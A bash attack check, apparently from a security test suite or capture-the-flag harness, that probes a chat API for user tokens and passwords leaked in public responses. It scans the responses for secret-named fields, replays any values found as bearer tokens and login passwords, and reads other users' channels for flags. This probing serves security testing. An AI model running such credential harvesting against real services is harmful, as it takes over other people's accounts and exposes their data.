#!/usr/bin/env bash
# Attack: credentials that the API hands out by mistake.
#
# User objects are built from database rows. If the app returns the whole row,
# responses that anyone may read (a user profile, a member list, a message's
# author) can carry that user's token or password. The outsider scans every
# response it can get for token- and password-like fields, tries each value as
# a bearer token and as a login password, and reads with any that work.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
corpus=$( { recon "$t"; for c in $(channel_ids "$t"); do api "$t" GET "/api/channels/$c/members"; done; } )
# "field<TAB>value<TAB>username" for every suspicious field
found=$(printf '%s\n' "$corpus" | python3 -c '
import sys, json
KEYS = ("token", "tokens", "access_token", "auth_token", "api_key", "session", "password",
        "password_hash", "pw", "passwd", "secret")
def walk(o):
    if isinstance(o, dict):
        for k, v in o.items():
            if k.lower() in KEYS:
                for x in (v if isinstance(v, list) else [v]):
                    if isinstance(x, str) and x: print("%s\t%s\t%s" % (k, x, o.get("username", "")))
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        for x in o: walk(x)
for line in sys.stdin:
    try: walk(json.loads(line))
    except Exception: pass' | sort -u)
[ -z "$found" ] && exit 0
chs=$(channel_ids "$t")
printf '%s\n' "$found" | while IFS=$'\t' read -r key val user; do
  [ "$val" = "$t" ] && continue
  cand="$val"
  case "$(api "$cand" GET /api/auth/me)" in *'"username"'*) ;; *)
    cand=$(api "" POST /api/auth/login "$(python3 -c 'import json,sys;print(json.dumps({"username":sys.argv[1],"password":sys.argv[2]}))' "$user" "$val")" \
           | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token") or "")
except Exception: print("")');;
  esac
  [ -z "$cand" ] && continue
  for c in $chs; do read_channel "$cand" "$c"; done
  pages "$cand" "/api/search?q=FLAG"
done | flags
